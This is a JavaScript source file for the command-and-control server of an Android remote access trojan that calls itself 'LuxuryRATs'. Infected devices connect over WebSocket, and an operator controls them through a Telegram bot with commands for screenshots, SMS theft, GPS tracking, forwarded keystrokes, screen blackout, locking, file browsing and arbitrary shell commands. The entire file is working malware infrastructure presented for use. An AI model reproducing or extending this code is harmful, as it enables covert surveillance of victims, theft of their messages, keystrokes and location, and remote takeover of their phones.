const http = require('http');
const fs = require('fs');
const path = require('path');
const { WebSocketServer } = require('ws');
const TG = require('node-telegram-bot-api');

const cfg = JSON.parse(fs.readFileSync(path.join(__dirname, 'config.json'), 'utf8'));
const PORT = cfg.PORT, KEY = cfg.KEY, ADMIN = String(cfg.ADMIN_ID);
const devices = new Map(), panels = new Set();
let lastDev = null;

const server = http.createServer((req, res) => {
  let p = req.url.split('?')[0];
  if (p === '/crash' && req.method === 'POST') {
    let b = '';
    req.on('data', c => b += c);
    req.on('end', () => {
      fs.appendFileSync('/tmp/crash.log', '\n=== ' + new Date().toISOString() + '\n' + b);
      res.writeHead(200); res.end('ok');
    });
    return;
  }
  if (p === '/') p = '/index.html';
  fs.readFile(path.join(__dirname, 'public', p), (e, d) => {
    if (e) { res.writeHead(404); return res.end('404'); }
    const t = path.extname(p) === '.html' ? 'text/html' : 'text/plain';
    res.writeHead(200, { 'Content-Type': t }); res.end(d);
  });
});

const wss = new WebSocketServer({ server });

function toPanels(o) {
  const s = JSON.stringify(o);
  for (const p of panels) if (p.readyState === 1) p.send(s);
}

wss.on('connection', (ws, req) => {
  const u = new URL(req.url, 'http://x');
  const role = u.searchParams.get('role');

  if (role === 'panel') {
    panels.add(ws);
    ws.send(JSON.stringify({ type: 'list', devices: [...devices.keys()] }));
    ws.on('message', m => {
      try {
        const j = JSON.parse(m);
        const d = devices.get(j.to);
        if (d && d.readyState === 1) d.send(JSON.stringify(j.data));
      } catch {}
    });
    ws.on('close', () => panels.delete(ws));
    return;
  }

  if (role === 'device') {
    if (u.searchParams.get('key') !== KEY) { ws.close(); return; }
    const id = u.searchParams.get('id');
    devices.set(id, ws);
    toPanels({ type: 'online', id });
    bot.sendMessage(ADMIN, '🟢 <b>Conectado</b>\n<code>' + id + '</code>', { parse_mode: 'HTML' }).catch(() => {});
    ws.on('message', m => {
      try {
        const j = JSON.parse(m);
        toPanels({ type: 'data', id, data: j });
        if (j.type === 'key') bot.sendMessage(ADMIN, '⌨️ <b>' + j.pkg + '</b>\n' + j.text, { parse_mode: 'HTML' }).catch(() => {});
        if (j.type === 'info') lastDev = id;
      } catch {}
    });
    ws.on('close', () => {
      devices.delete(id);
      toPanels({ type: 'offline', id });
      bot.sendMessage(ADMIN, '🔴 <b>Desconectado</b>\n<code>' + id + '</code>', { parse_mode: 'HTML' }).catch(() => {});
    });
  }
});

const bot = new TG(cfg.BOT_TOKEN, { polling: true });

function dev(id) { return devices.get(id || lastDev); }
function send(id, obj) { const d = dev(id); if (d && d.readyState === 1) d.send(JSON.stringify(obj)); }
function reply(c, t) { bot.sendMessage(c.chat.id, t, { parse_mode: 'HTML' }).catch(() => {}); }

bot.on('message', m => {
  if (String(m.chat.id) !== ADMIN) return;
  const t = (m.text || '').trim();
  if (t === '/start') return reply(m, '👑 <b>LuxuryRATs</b>\n/devices · /snap · /sms · /gps · /read · /black · /unblack · /lock · /files &lt;ruta&gt; · /sh &lt;cmd&gt;');
  if (t === '/devices') {
    if (!devices.size) return reply(m, 'Sin dispositivos.');
    return reply(m, [...devices.keys()].map((k, i) => (i + 1) + '. <code>' + k + '</code>').join('\n'));
  }
  if (t === '/snap') { send(lastDev, { cmd: 'screen' }); return reply(m, '📸 Pedida'); }
  if (t === '/sms') { send(lastDev, { cmd: 'sms' }); return reply(m, '📨 Pedida'); }
  if (t === '/gps') { send(lastDev, { cmd: 'gps' }); return reply(m, '📍 Pedida'); }
  if (t === '/read') { send(lastDev, { cmd: 'read' }); return reply(m, '📖 Leyendo'); }
  if (t === '/black') { send(lastDev, { cmd: 'black' }); return reply(m, '⬛ Negro'); }
  if (t === '/unblack') { send(lastDev, { cmd: 'unblack' }); return reply(m, '⬜ Normal'); }
  if (t === '/lock') { send(lastDev, { cmd: 'shell', cmdline: 'input keyevent 26' }); return reply(m, '🔒'); }
  if (t.startsWith('/files ')) { send(lastDev, { cmd: 'files', path: t.slice(7) }); return reply(m, '📁'); }
  if (t.startsWith('/sh ')) { send(lastDev, { cmd: 'shell', cmdline: t.slice(4) }); return reply(m, '💻'); }
});

// eventos al movil -> telegram
wss.on('connection', () => {});

server.listen(PORT, () => console.log('[SYS] ' + PORT));
